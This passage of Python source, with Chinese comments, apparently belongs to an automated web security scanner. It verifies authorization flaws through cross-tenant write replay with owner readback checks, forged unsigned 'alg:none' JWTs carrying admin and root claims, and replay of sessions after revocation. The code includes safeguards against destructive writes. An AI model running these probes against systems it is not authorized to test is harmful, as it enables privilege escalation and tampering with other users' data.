                source="harness:multi_actor_replay:observed_write_boundary",
                tier=verdict.get("tier") if verdict.get("tier") in evidence_assert.VERDICT_TIERS
                else evidence_assert.TIER_T1,
                extra={"write_probe": wp_meta},
            )

        # 1b. 无观测边界：破坏性路径先阻断；无请求体发现型写路由对 unauth_access 退回只读 GET 边界；其余做空体预检
        if _write_replay_is_destructive(method, endpoint):
            return _record_skip(
                "write_probe_destructive_endpoint_skipped",
                "默认黑盒档拒绝对破坏性写方法/动作端点（DELETE 或 delete/revoke/logout 等）发送任何写预检",
                actor_id="anonymous",
            )
        rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
        declared_body = contracts.sanitize_param_names(rc.get("body_params") or ())
        if not declared_body:
            declared_body = contracts.sanitize_param_names(task.get("focus_params") or ())
        if not declared_body and attack == "unauth_access" and method in ("PUT", "PATCH") and isinstance(task, dict):
            return run_multi_actor_replay(
                dict(task, method="GET", discovered_method=method),
                attempts, runtime, attempts_out=attempts_out,
            )
        if (
            method not in ("POST", "PUT", "PATCH")
            or not declared_body
        ):
            return _record_skip(
                "write_probe_disabled",
                "未授权 --allow-state-probe 且端点不满足零副作用空校验预检条件，禁止发送写请求",
                actor_id="anonymous",
            )
        actors = _select_write_replay_actors(
            task, runtime, endpoint=endpoint, ownership_index=ownership_index,
        )
        if actors.get("error") and attack == "unauth_access":
            actor_id = "anonymous"
            sessions = actors.get("sessions") or {}
        elif actors.get("error"):
            return _record_skip(
                str(actors.get("error") or "write_identity_unavailable"),
                "缺少可用于跨身份空校验预检的同源会话，拒绝发送写请求",
                actor_id="anonymous",
            )
        else:
            actor_id = actors["picked_id"]
            sessions = actors.get("sessions") or {}
        pre_headers = {}
        rc_ct = str(rc.get("content_type") or "").strip()
        if rc_ct:
            pre_headers["Content-Type"] = rc_ct.split(";")[0].strip()
        prev_ident = tools.identity_snapshot()[1]
        orig_sessions = task_auth.get("sessions") if isinstance(task_auth, dict) else None
        w_resp = None
        try:
            if isinstance(task_auth, dict):
                task_auth["sessions"] = sessions
            if actor_id != "anonymous":
                tools.set_identity(actor_id, sessions=sessions)
                try:
                    w_resp = req_fn(
                        method, endpoint, identity=actor_id, data=b"",
                        headers=pre_headers or None, timeout=10, allow_redirects=False,
                    )
                except TypeError:
                    w_resp = req_fn(
                        method, endpoint, data=b"",
                        headers=pre_headers or None, timeout=10, allow_redirects=False,
                    )
            else:
                w_resp = iso_fn(
                    method, endpoint, data=b"", headers=pre_headers or None,
                    timeout=10, allow_redirects=False,
                )
        except Exception as exc:                                  # noqa: BLE001
            if isinstance(task_auth, dict):
                task_auth["sessions"] = orig_sessions
            if prev_ident:
                try:
                    tools.set_identity(prev_ident, sessions=orig_sessions if isinstance(orig_sessions, dict) else None)
                except Exception:                                 # noqa: BLE001
                    pass
            return _record_skip(
                "write_preflight_request_error",
                "零副作用空校验预检请求异常：%s" % type(exc).__name__,
                actor_id=actor_id,
            )
        finally:
            if isinstance(task_auth, dict):
                task_auth["sessions"] = orig_sessions
            if prev_ident:
                try:
                    tools.set_identity(prev_ident, sessions=orig_sessions if isinstance(orig_sessions, dict) else None)
                except Exception:                                 # noqa: BLE001
                    pass
        w_st = getattr(w_resp, "status_code", None)
        w_body = getattr(w_resp, "text", None) or ""
        actual = getattr(w_resp, "identity_used", None)
        used_id = actual.strip() if isinstance(actual, str) and actual.strip() else actor_id
        try:
            p_ref, p_ln, p_lp = audit_fn(
                rundir, method=method, url=endpoint, request_body="",
                status=w_st, body=w_body[:600], identity=used_id,
                source="write_empty_preflight",
                extra={"phase": "empty_validation_preflight", "mode": "blackbox_no_side_effect"},
            )
        except Exception:                                         # noqa: BLE001
            p_ref, p_ln, p_lp = "", 0, ""
        wp_meta = {
            "mode": "empty_validation_preflight",
            "actor": used_id, "method": method, "target_url": endpoint,
            "status": w_st, "empty_body": True,
        }
        if isinstance(w_st, int) and (200 <= w_st < 300):
            resp_obj = types.SimpleNamespace(
                status_code=w_st, text=w_body,
                headers=_lower_headers(getattr(w_resp, "headers", None)),
                identity_used=used_id,
            )
            ctx = _build_ctx(
                task, actor_id=used_id, req_method=method, req_url=endpoint,
                req_body="", resp=resp_obj, runtime=runtime,
                extra={"ownership": ownership_index, "write_probe": wp_meta},
            )
            verdict = evidence_assert.assess_evidence(
                kind, w_body, json.dumps({"method": method, "url": endpoint, "body": ""}),
                w_st, "", context=ctx,
                proposition={"principal": used_id, "action": method, "resource": endpoint},
            )
            verdict = _pin_task_resource(verdict, endpoint)
            if verdict.get("tier") in (evidence_assert.TIER_T2, evidence_assert.TIER_T3):
                return _finish_verdict(
                    verdict, actor_id=used_id, method_used=method, url_used=endpoint,
                    req_body="", body_text=w_body, status_for_att=w_st,
                    refs=[p_ref] if p_ref else [], ref_log_path=p_lp, ref_audit_line=p_ln,
                    source="harness:multi_actor_replay:empty_write_preflight",
                    extra_fields={"write_probe": wp_meta},
                )
        return _append_plain_attempt(
            w_st, w_body, used_id,
            "默认黑盒无副作用档仅执行空校验预检（HTTP %s），未确认跨身份持久化写入" % (w_st,),
            ref=p_ref, refs=[p_ref] if p_ref else [],
            method_used=method, url_used=endpoint,
            source="harness:multi_actor_replay:empty_write_preflight",
            tier=evidence_assert.TIER_EXPLAINED,
            extra={"write_probe": wp_meta}, log_path=p_lp, audit_line=p_ln,
        )

    # 2. 显式 --allow-state-probe：仅对非破坏性写端点做跨租户重放与属主读回比对
    if _write_replay_is_destructive(method, endpoint):
        return _record_skip(
            "write_probe_destructive_endpoint_skipped",
            "拒绝对破坏性写方法/动作端点（DELETE 或 delete/revoke/logout 等）执行跨租户写重放",
            actor_id="anonymous",
        )
    actors = _select_write_replay_actors(
        task, runtime, endpoint=endpoint, ownership_index=ownership_index,
    )
    if actors.get("error"):
        return _record_skip(
            str(actors.get("error") or "write_identity_unavailable"),
            "跨租户写重放缺少可用同源主体或属主读回身份，零写请求退出",
            actor_id=str(actors.get("picked_id") or "anonymous"),
        )
    picked_id = actors["picked_id"]
    reader_id = actors["reader_id"]
    sessions = actors.get("sessions") or {}
    target_url = endpoint
    if contracts.has_placeholders(endpoint):
        cands = _cross_identity_candidate_urls(
            endpoint, ownership_index, current_actor=picked_id, limit=4,
        )
        if not cands:
            return _record_skip(
                "write_candidate_url_unavailable",
                "模板端点未能从 L0 归属表生成真实跨身份候选 URL，零写请求退出",
                actor_id=picked_id,
            )
        target_url = cands[0]

    prev_identity = tools.identity_snapshot()[1]
    orig_task_sessions = task_auth.get("sessions") if isinstance(task_auth, dict) else None
    patched_sessions = False
    if isinstance(task_auth, dict):
        task_auth["sessions"] = sessions
        patched_sessions = True

    def _restore_identity():
        if isinstance(task_auth, dict) and patched_sessions:
            task_auth["sessions"] = orig_task_sessions
        if prev_identity:
            try:
                tools.set_identity(
                    prev_identity,
                    sessions=orig_task_sessions if isinstance(orig_task_sessions, dict) else sessions,
                )
            except Exception:                                     # noqa: BLE001
                pass
        else:
            tools.set_identity("anonymous")

    def _call_as(actor_id, call_method, call_url, **kw):
        tools.set_identity(actor_id, sessions=sessions)
        kw = dict(kw)
        try:
            return req_fn(call_method, call_url, identity=actor_id, **kw)
        except TypeError:
            return req_fn(call_method, call_url, **kw)

    try:
        readback_urls = _write_readback_candidates(task, target_url, runtime, ownership_index)
        pre_pages = {}
        for rb_u in readback_urls[:4]:
            try:
                r_pre = _call_as(reader_id, "GET", rb_u, timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                continue
            pre_st = getattr(r_pre, "status_code", None)
            pre_body = getattr(r_pre, "text", None) or ""
            pre_actual = getattr(r_pre, "identity_used", None) or reader_id
            try:
                pre_ref, pre_ln, pre_lp = audit_fn(
                    rundir, method="GET", url=rb_u, status=pre_st, body=pre_body[:600],
                    identity=pre_actual, source="write_authz_probe",
                    extra={"phase": "owner_readback_before", "target_method": method, "target_url": target_url},
                )
            except Exception:                                     # noqa: BLE001
                pre_ref, pre_ln, pre_lp = "", 0, ""
            if isinstance(pre_st, int) and 200 <= pre_st < 300 and pre_body.strip():
                ct_pre = _lower_headers(getattr(r_pre, "headers", None)).get("content-type", "")
                pre_pages[rb_u] = {
                    "url": rb_u, "status": pre_st, "body": pre_body,
                    "ref": pre_ref, "content_type": ct_pre,
                    "log_path": pre_lp, "audit_line": pre_ln, "identity": pre_actual,
                }
                if pre_pages:
                    break
        if not pre_pages:
            return _record_skip(
                "write_owner_readback_baseline_unavailable",
                "属主读回未取得可用 2xx 基线快照，拒绝向目标发送写请求",
                actor_id=reader_id,
            )

        rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
        body_params = contracts.sanitize_param_names(rc.get("body_params") or ())
        if not body_params:
            form_defaults = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
            body_params = contracts.sanitize_param_names(list(form_defaults.keys()))
        if not body_params:
            body_params = contracts.sanitize_param_names(
                list(task.get("focus_params") or ()) + list(task.get("need_params") or ())
            )
        safe_fields = [f for f in body_params if not _WRITE_PROBE_UNSAFE_FIELD_RE.search(f)]
        if body_params and not safe_fields:
            return _record_skip(
                "write_probe_no_safe_field",
                "写接口仅暴露认证/特权/租户敏感字段，拒绝自动写入避免越界副作用",
                actor_id=picked_id,
            )
        target_field = safe_fields[0] if safe_fields else ""
        json_mode = _write_contract_json_mode(task)
        marker = "parallax_probe_%s" % uuid.uuid4().hex[:12]
        param_types = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}
        target_val = None
        expect_marker = ""
        if target_field:
            ptype = param_types.get(target_field)
            target_val = _write_readback_value_from_before(target_field, ptype, pre_pages, marker)
            if isinstance(target_val, str) and marker in target_val:
                expect_marker = marker
            payload = _write_probe_payload(task, target_field, target_val, json_mode=json_mode)
        else:
            payload = {}
        req_desc = json.dumps(payload, ensure_ascii=False, default=str)
        try:
            tools.set_identity(picked_id, sessions=sessions)
            w_resp, used_enc, audit_body = _send_write_with_contract(
                lambda _m, _u, **kw: _call_as(picked_id, _m, _u, **kw),
                task, method, target_url, payload,
            )
        except Exception as exc:                                  # noqa: BLE001
            return _record_skip(
                "write_probe_request_error",
                "跨租户写请求异常：%s" % type(exc).__name__,
                actor_id=picked_id,
            )
        if w_resp is None:
            return _record_skip(
                "write_probe_no_response",
                "跨租户写请求未取得响应，跳过后续读回与判定",
                actor_id=picked_id,
            )
        w_st = getattr(w_resp, "status_code", None)
        w_body = getattr(w_resp, "text", None) or ""
        actual_used_raw = getattr(w_resp, "identity_used", None)
        if not isinstance(actual_used_raw, str) or not actual_used_raw.strip():
            return _record_skip(
                "write_probe_missing_identity_used",
                "跨租户写重放响应缺少实际执行身份（identity_used），拒绝归因",
                actor_id=picked_id,
            )
        actual_used = actual_used_raw.strip()
        if actual_used != picked_id:
            return _record_skip(
                "write_probe_identity_mismatch",
                "跨租户写重放实际身份（%s）与预期（%s）不一致，拒绝归因" % (actual_used, picked_id),
                actor_id=actual_used,
            )
        try:
            w_ref, w_ln, w_lp = audit_fn(
                rundir, method=method, url=target_url,
                request_body=audit_body or req_desc, status=w_st,
                body=w_body[:600], identity=actual_used, source="write_authz_probe",
                extra={
                    "phase": "cross_tenant_write", "encoding": used_enc,
                    "owner_reader": reader_id, "payload_fields": sorted(payload.keys()),
                },
            )
        except Exception:                                         # noqa: BLE001
            w_ref, w_ln, w_lp = "", 0, ""
        if not _is_write_accepted_response(w_resp, target_url):
            return _append_plain_attempt(
                w_st, w_body, actual_used,
                "跨租户写请求未被接受（HTTP %r），未形成持久化写入" % (w_st,),
                req_body=req_desc, ref=w_ref, refs=[w_ref] if w_ref else [],
                method_used=method, url_used=target_url,
                source="harness:multi_actor_replay:write_probe",
                tier=evidence_assert.TIER_EXPLAINED,
                extra={"write_probe": {
                    "mode": "cross_tenant_write", "actor": actual_used,
                    "method": method, "target_url": target_url,
                    "write_status": w_st, "write_accepted": False,
                }},
                log_path=w_lp, audit_line=w_ln,
            )

        best_diff = best_before = best_after = None
        for rb_u, page in pre_pages.items():
            try:
                r_after = _call_as(reader_id, "GET", rb_u, timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                continue
            aft_st = getattr(r_after, "status_code", None)
            aft_body = getattr(r_after, "text", None) or ""
            aft_actual = getattr(r_after, "identity_used", None) or reader_id
            try:
                aft_ref, aft_ln, aft_lp = audit_fn(
                    rundir, method="GET", url=rb_u, status=aft_st, body=aft_body[:600],
                    identity=aft_actual, source="write_authz_probe",
                    extra={"phase": "owner_readback_after", "target_method": method, "target_url": target_url},
                )
            except Exception:                                     # noqa: BLE001
                aft_ref, aft_ln, aft_lp = "", 0, ""
            if not (isinstance(aft_st, int) and 200 <= aft_st < 300 and aft_body.strip()):
                continue
            ct_after = _lower_headers(getattr(r_after, "headers", None)).get("content-type", "")
            diff = evidence_assert.assess_write_readback_diff(
                page.get("body") or "", aft_body,
                marker=expect_marker,
                before_status=page.get("status"), after_status=aft_st,
                content_type=ct_after or page.get("content_type") or "",
            )
            diff_verified = False
            if diff.get("changed") and diff.get("kind") not in ("dirty", "unchanged"):
                if expect_marker:
                    # 字符串探针：必须确认为本次唯一受控标记新增入库，排除 view_count / CSRF nonce 等无关动态字段假阳性
                    diff_verified = bool(diff.get("marker_added") is True)
                elif target_field:
                    # 数值/布尔/结构化探针：必须确认为目标字段本身发生 JSON 键值变更
                    diff_verified = bool(
                        diff.get("kind") == "json_diff"
                        and target_field in (diff.get("changed_keys") or ())
                    )
                else:
                    # 无参动作型写端点（如 /export）：要求结构化 JSON 字段变化（拒绝纯 HTML 动态随机文本噪声）
                    diff_verified = bool(
                        diff.get("kind") == "json_diff" and bool(diff.get("changed_keys"))
                    )
            if diff_verified:
                best_diff = diff
                best_before = page
                best_after = {
                    "url": rb_u, "status": aft_st, "body": aft_body,
                    "ref": aft_ref, "content_type": ct_after,
                    "log_path": aft_lp, "audit_line": aft_ln, "identity": aft_actual,
                }
                break
        if best_diff is None or best_before is None or best_after is None:
            return _append_plain_attempt(
                w_st, w_body, actual_used,
                "跨租户写请求返回 2xx，但属主读回前后快照未观测到持久化变更（不判定）",
                req_body=req_desc, ref=w_ref, refs=[r for r in (w_ref,) if r],
                method_used=method, url_used=target_url,
                source="harness:multi_actor_replay:write_probe",
                tier=evidence_assert.TIER_EXPLAINED,
                extra={"write_probe": {
                    "mode": "cross_tenant_write", "actor": actual_used,
                    "method": method, "target_url": target_url,
                    "write_status": w_st, "write_accepted": True,
                    "readback_changed": False,
                }},
                log_path=w_lp, audit_line=w_ln,
            )

        wp_meta = {
            "mode": "cross_tenant_write", "actor": actual_used,
            "owner_reader": best_after.get("identity") or reader_id,
            "method": method, "target_url": target_url,
            "write_status": w_st, "write_accepted": True, "write_encoding": used_enc,
            "readback_url": best_after["url"],
            "readback_before_status": best_before.get("status"),
            "readback_after_status": best_after.get("status"),
            "changed": True, "changed_kind": best_diff.get("kind"),
            "changed_keys": list(best_diff.get("changed_keys") or []),
            "owner": actors.get("owner_value") or "",
        }
        snaps = {
            "before": best_before.get("body") or "",
            "after": best_after.get("body") or "",
            "action_count": 1,
            "readback_url": best_after["url"],
            "changed": True,
            "changed_keys": list(best_diff.get("changed_keys") or []),
        }
        after_resp_obj = types.SimpleNamespace(
            status_code=best_after.get("status"), text=best_after.get("body") or "",
            headers={"Content-Type": best_after.get("content_type") or "application/json"},
            identity_used=best_after.get("identity") or reader_id,
        )
        ctx = _build_ctx(
            task, actor_id=actual_used, req_method=method, req_url=target_url,
            req_body=audit_body or req_desc, resp=after_resp_obj,
            baseline={
                "actor": best_before.get("identity") or reader_id,
                "url": best_before.get("url"), "method": "GET",
                "status": best_before.get("status"),
                "headers": {"content-type": best_before.get("content_type") or ""},
                "body": best_before.get("body") or "",
            },
            contrast={
                "actor": best_after.get("identity") or reader_id,
                "url": best_after.get("url"), "method": "GET",
                "status": best_after.get("status"),
                "headers": {"content-type": best_after.get("content_type") or ""},
                "body": best_after.get("body") or "",
            },
            runtime=runtime,
            extra={"ownership": ownership_index, "write_probe": wp_meta, "snapshots": snaps},
        )
        verdict = evidence_assert.assess_evidence(
            kind, best_after.get("body") or "",
            json.dumps({"method": method, "url": target_url, "body": payload}, ensure_ascii=False, default=str),
            best_after.get("status"), "", context=ctx,
            proposition={"principal": actual_used, "action": method, "resource": target_url},
        )
        verdict = _pin_task_resource(verdict, endpoint)
        refs = [
            r for r in dict.fromkeys((
                w_ref, best_before.get("ref"), best_after.get("ref"),
            )) if isinstance(r, str) and r
        ]
        return _finish_verdict(
            verdict, actor_id=actual_used, method_used=method, url_used=target_url,
            req_body=req_desc, body_text=best_after.get("body") or "",
            status_for_att=best_after.get("status"), refs=refs,
            ref_log_path=w_lp, ref_audit_line=w_ln,
            source="harness:multi_actor_replay:write_probe",
            extra_fields={"write_probe": wp_meta, "snapshots": snaps},
            finding_endpoint=endpoint if target_url == endpoint else target_url,
        )
    finally:
        _restore_identity()


def run_multi_actor_replay(task, attempts, runtime, *, attempts_out=None):
    attack = str(task.get("attack") or "").strip().lower()
    kind = _resolve_replay_kind(attack)
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn = runtime["request_fn"]
    iso_fn = runtime["isolated_request_fn"]
    audit_fn = runtime["audit_fn"]
    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    auth_ctx = runtime.get("auth_context") or {}

    if not endpoint:
        return None

    # 0.9 若端点仍含占位符且存在 resource_graph 真实绑定，自动回填真实对象 ID（含属主记录）
    if contracts.has_placeholders(endpoint) and rundir:
        try:
            try:
                from . import resource_graph as _rg_mod
            except ImportError:
                import resource_graph as _rg_mod
            _rg_data = _rg_mod.load_resource_graph(rundir)
            _rg_bound = _rg_mod.resolve_consumer_binding(_rg_data, task)
            if _rg_bound and _rg_bound.get("object_id"):
                _new_ep = _rg_mod.bind_url_placeholder(endpoint, str(_rg_bound["object_id"]))
                if _new_ep and not contracts.has_placeholders(_new_ep):
                    endpoint = _new_ep
                    task = dict(task, endpoint=_new_ep, bound_object_id=str(_rg_bound["object_id"]))
                    if _rg_bound.get("owner_identity"):
                        task["bound_owner_identity"] = str(_rg_bound["owner_identity"])
        except Exception:                                         # noqa: BLE001
            pass

    # 1.0 受控写方法（POST/PUT/PATCH/DELETE）越权判定
    if method in contracts.WRITE_METHODS and attack in ("idor", "func_authz", "unauth_access"):
        if write_authz_replay_enabled():
            return _run_write_authz_replay(task, attempts, runtime, attempts_out=attempts_out)
        if (
            attack == "unauth_access"
            and method in ("PUT", "PATCH", "DELETE")
            and not resolve_state_probe_allowed(runtime.get("allow_state_probe"))
            and isinstance(task, dict)
        ):
            task = dict(task, method="GET", discovered_method=method)
            method = "GET"
        else:
            return None

    l0_ownership_index = _ownership_index_for_runtime(runtime)

    def _own_extra(extra=None):
        merged = dict(extra) if isinstance(extra, dict) else {}
        if "ownership" not in merged:
            merged["ownership"] = l0_ownership_index
        return merged

    # 1a. JWT alg=none 专用探测
    if attack == "jwt_alg_none":
        if method not in ("GET", "HEAD"):
            if attempts_out is not None:
                _append_attempt(gate_skip_attempt(
                    mk_att, task, "jwt_alg_none_method_unsupported",
                    "alg:none 令牌探针只允许 GET/HEAD，拒绝向写方法重放伪造令牌",
                    source="alg_none_skipped"), attempts_out)
            return None
        try:
            bare = iso_fn(method, endpoint, timeout=10, verify=False)
        except Exception:                                         # noqa: BLE001
            return None
        bare_st = getattr(bare, "status_code", None)
        if bare_st not in (401, 403):
            return None
        bare_ref, _bln, _blp = audit_fn(
            rundir, method=method, url=endpoint, status=bare_st,
            body="", identity="anonymous", source="alg_none", redact_body=True,
            extra={"phase": "bare_control"},
        )
        identity_rows = [
            i for i in (auth_ctx.get("identities") or ())
            if isinstance(i, dict) and i.get("identity_id")
        ]
        claim_candidates = []
        seen_claims = set()
        _ep_orig_alg = contracts.url_origin(endpoint)
        _bb_priv_roles = []
        if rundir and _ep_orig_alg:
            try:
                _bb_alg = state.get_origin_blackboard(rundir, _ep_orig_alg)
                for _br in (_bb_alg.get("role_enums") or ()):
                    if (
                        isinstance(_br, str)
                        and _br.strip()
                        and _br.strip().lower() not in _LOW_PRIV_ROLE_ENUMS
                        and _br.strip() not in _bb_priv_roles
                    ):
                        _bb_priv_roles.append(_br.strip())
            except Exception:                                     # noqa: BLE001
                _bb_priv_roles = []
        for _br in _bb_priv_roles[:4]:
            for ident in identity_rows:
                iid = str(ident.get("identity_id") or "").strip()
                if iid:
                    claim_candidates.append((iid, _br))
            for sub in ("admin", "parallax-derived"):
                claim_candidates.append((sub, _br))
        for ident in identity_rows:
            iid = str(ident.get("identity_id") or "").strip()
            claims = ident.get("claims") if isinstance(ident.get("claims"), dict) else {}
            role = str(claims.get("role") or "").strip()
            if iid and role:
                claim_candidates.append((iid, role))
            for r in ("operator", "admin", "user"):
                if iid:
                    claim_candidates.append((iid, r))
        for sub in ("admin", "parallax-derived"):
            for r in ("operator", "admin", "user", "superadmin", "root"):
                claim_candidates.append((sub, r))
        forged_resp = None
        forged_tok = None
        for sub, role in claim_candidates[:12]:
            claims = {"sub": sub, "role": role, "exp": 9999999999}
            if role.lower() in ("admin", "superadmin", "root"):
                claims["is_admin"] = True
            key = json.dumps(claims, sort_keys=True)
            if key in seen_claims:
                continue
            seen_claims.add(key)
            tok = outputs.forge_jwt(None, claims=claims, alg="none")
            try:
                r = iso_fn(method, endpoint, headers={"Authorization": "Bearer " + tok},
                           timeout=10, verify=False)
            except Exception:                                     # noqa: BLE001
                continue
            forged_resp, forged_tok = r, tok
            if isinstance(getattr(r, "status_code", None), int) and 200 <= r.status_code < 300:
                break
        if forged_resp is None:
            return None
        alg_ref, aln, alp = audit_fn(
            rundir, method=method, url=endpoint, status=forged_resp.status_code,
            body=(forged_resp.text or "")[:400], identity="forged:alg_none",
            source="alg_none", redact_body=True, extra={"phase": "forged_probe"},
        )
        ctx = _build_ctx(
            task, actor_id="forged:alg_none", req_method=method, req_url=endpoint,
            req_headers={"Authorization": "Bearer " + str(forged_tok or "")},
            resp=forged_resp,
            baseline={"actor": "anonymous", "status": bare_st, "headers": _lower_headers(bare.headers), "body": bare.text or ""},
            contrast={"actor": "forged:alg_none", "status": forged_resp.status_code, "headers": _lower_headers(forged_resp.headers), "body": forged_resp.text or ""},
            runtime=runtime,
            extra=_own_extra({"jwt_alg_none": {"alg": "none", "forged": bool(forged_tok)}}),
        )
        verdict = evidence_assert.assess_evidence(
            "jwt_alg_none", forged_resp.text or "", json.dumps({"alg": "none", "token": bool(forged_tok)}),
            forged_resp.status_code, "", context=ctx,
        )
        verdict = _pin_task_resource(verdict, endpoint)
        passed = bool(verdict.get("passed"))
        reason = str(verdict.get("reason") or "")
        supported = bool(verdict.get("supported"))
        ev_refs = [r for r in (bare_ref, alg_ref) if r]
        att = mk_att(task, method, endpoint, None, forged_resp.status_code,
                     forged_resp.text or "", bool(passed and supported), reason, source="alg_none")
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=alg_ref or bare_ref, ev_refs=ev_refs, log_path=alp, audit_line=aln)
        if not (passed and supported):
            if attempts_out is not None:
                _append_attempt(att, attempts_out)
            # D11: alg:none 未命中时，在严格双基线（匿名 401/403 + 篡改签名 401/403）前提下执行高级密钥链探测
            if os.environ.get("FX_JWT_KEYCHAIN", "1").strip() != "0":
                return _run_jwt_keychain_probes(
                    task, endpoint=endpoint, method=method, bare=bare, bare_st=bare_st,
                    bare_ref=bare_ref, claims={"sub": "admin", "role": "admin", "is_admin": True, "exp": 9999999999},
                    iso_fn=iso_fn, audit_fn=audit_fn, mk_att=mk_att, attach_att=attach_att,
                    runtime=runtime, rundir=rundir, attempts_out=attempts_out,
                    extra_ctx_fn=_own_extra,
                )
            return None
        _alg_origin = contracts.url_origin(endpoint)
        if rundir and forged_tok and _alg_origin:
            try:
                state.record_derived_artifact(
                    rundir,
                    {
                        "kind": "bearer_jwt",
                        "name": "jwt_alg_none.token",
                        "value": str(forged_tok).strip(),
                        "origin": endpoint,
                        "source_task_id": str(task.get("task_id") or ""),
                        "source_ref": alg_ref or bare_ref,
                    },
                    target_origin=_alg_origin,
                )
            except (ValueError, OSError):
                pass
        return _commit_confirmed_finding(
            task, [att], attempts_out, attack="jwt_alg_none", endpoint=endpoint, method=method,
            title=f"接受 alg:none 无签名 JWT：{endpoint}", model_evidence=(forged_resp.text or ""),
            request={"method": method, "url": endpoint, "body": None},
            response_short=(forged_resp.text or ""), evidence_ref=alg_ref or bare_ref, evidence_refs=ev_refs,
            source="harness:multi_actor_replay", reason=reason, verdict=verdict,
        )

    # 1b. stale_session：匿名对照 → 固定会话 → 注销/撤销 → 重放受保护读页
    if attack == "stale_session":
        rb_url = _infer_readback_url(task, endpoint)
        task_auth = runtime.get("task_auth") or {}
        iid = str(task_auth.get("identity_id") or "anonymous")
        if not rb_url or iid == "anonymous":
            return None
        _id_ctx = tools._identity_state()
        _act_mat = _id_ctx.material.get(_id_ctx.active_identity) if isinstance(getattr(_id_ctx, "material", None), dict) else None
        _has_pin_key = isinstance(_act_mat, dict) and ("pin_session" in _act_mat)
        _orig_pin_val = _act_mat.get("pin_session") if isinstance(_act_mat, dict) else None

        anon_resp = None
        anon_st = None
        anon_txt = ""
        anon_hdrs = {}
        anon_ref = ""
        if callable(iso_fn):
            try:
                if isinstance(_act_mat, dict):
                    _act_mat["pin_session"] = False
                anon_resp = iso_fn("GET", rb_url, timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                anon_resp = None
            finally:
                if isinstance(_act_mat, dict):
                    if _has_pin_key:
                        _act_mat["pin_session"] = _orig_pin_val
                    else:
                        _act_mat.pop("pin_session", None)
        if anon_resp is not None:
            anon_st = getattr(anon_resp, "status_code", None)
            anon_txt = getattr(anon_resp, "text", None) or ""
            anon_hdrs = _lower_headers(getattr(anon_resp, "headers", None))
            anon_ref, _aln, _alp = audit_fn(
                rundir, method="GET", url=rb_url, status=anon_st,
                body=anon_txt[:400], identity="anonymous", source="stale_session",
                extra={"phase": "anon_control"},
            )

        try:
            if isinstance(_act_mat, dict) and _id_ctx.active_identity == iid:
                _act_mat["pin_session"] = True
            pre = req_fn("GET", rb_url, timeout=10, allow_redirects=False)
            rev = req_fn(method, endpoint, timeout=10, allow_redirects=False)
            post = req_fn("GET", rb_url, timeout=10, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            return None
        finally:
            if isinstance(_act_mat, dict) and _id_ctx.active_identity == iid:
                if _has_pin_key:
                    _act_mat["pin_session"] = _orig_pin_val
                else:
                    _act_mat.pop("pin_session", None)
        pre_ref, _pln, _plp = audit_fn(
            rundir, method="GET", url=rb_url, status=pre.status_code,
            body=(pre.text or "")[:400], identity=iid, source="stale_session",
            extra={"phase": "pre_revoke"},
        )
        rev_ref, _rln, _rlp = audit_fn(
            rundir, method=method, url=endpoint, status=rev.status_code,
            body=(rev.text or "")[:400], identity=iid, source="stale_session",
            extra={"phase": "revoke"},
        )
        post_ref, post_ln, post_lp = audit_fn(
            rundir, method="GET", url=rb_url, status=post.status_code,
            body=(post.text or "")[:400], identity=iid, source="stale_session",
            extra={"phase": "post_revoke_replay"},
        )
        extra_stale = {
            "revoke_status": rev.status_code,
            "anon_status": anon_st,
            "anon_body": anon_txt,
            "anon_headers": anon_hdrs,
        }
        ctx = _build_ctx(
            task, actor_id=iid, req_method="GET", req_url=rb_url, resp=post,
            baseline={"actor": iid, "status": pre.status_code, "headers": _lower_headers(pre.headers), "body": pre.text or ""},
            contrast={"actor": iid, "status": post.status_code, "headers": _lower_headers(post.headers), "body": post.text or ""},
            runtime=runtime, extra=_own_extra(extra_stale),
        )
        assert_args_json = json.dumps({
            "revoke_status": rev.status_code,
            "anon_status": anon_st,
            "anon_body": anon_txt,
        }, ensure_ascii=False)
        verdict = _pin_task_resource(
            evidence_assert.assess_evidence(
                "stale_session", post.text or "", assert_args_json,
                post.status_code, "", context=ctx,
            ),
            endpoint,
        )
        passed = bool(verdict.get("passed"))
        reason = str(verdict.get("reason") or "")
        supported = bool(verdict.get("supported"))
        ev_refs = [r for r in (anon_ref, pre_ref, rev_ref, post_ref) if r]
        att = mk_att(task, "GET", rb_url, None, post.status_code, post.text or "",
                     bool(passed and supported), reason, source="stale_session")
        att["identity_used"] = iid
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=post_ref or rev_ref, ev_refs=ev_refs, log_path=post_lp, audit_line=post_ln)
        if not (passed and supported):
            fnd_t2 = _t2_finding_for(
                task, verdict, attack="stale_session", endpoint=endpoint, method=method,
                reason=reason, evidence_ref=post_ref or rev_ref, evidence_refs=ev_refs,
                body=post.text or "", source="harness:multi_actor_replay:stale_session",
            )
            if fnd_t2 is not None:
                _project_assert_fields(att, fnd_t2)
            if attempts_out is not None:
                _append_attempt(att, attempts_out)
            return fnd_t2
        return _commit_confirmed_finding(
            task, [att], attempts_out, attack="stale_session", endpoint=endpoint, method=method,
            title=f"撤销/注销后旧会话令牌仍可访问受保护接口：{rb_url}",
            model_evidence=(post.text or ""), request={"method": "GET", "url": rb_url, "body": None},
            response_short=(post.text or ""), evidence_ref=post_ref or rev_ref, evidence_refs=ev_refs,
            source="harness:multi_actor_replay", reason=reason, verdict=verdict,
        )

    # 1c. idor / unauth_access / func_authz / auth_bypass 匿名与跨身份对照
    if attack not in ("idor", "unauth_access", "func_authz", "auth_bypass") or method != "GET":
        return None

    def _build_att(status_code, body_text, ok_flag, why_text, *, actor_id, req_url=None):
        eff_url = str(req_url or endpoint)
        try:
            att_obj = mk_att(
                task, "GET", eff_url, None, status_code, body_text,
                ok_flag, why_text, source="multi_actor_replay", identity_used=actor_id,
            )
        except TypeError:
            att_obj = mk_att(
                task, "GET", eff_url, None, status_code, body_text,
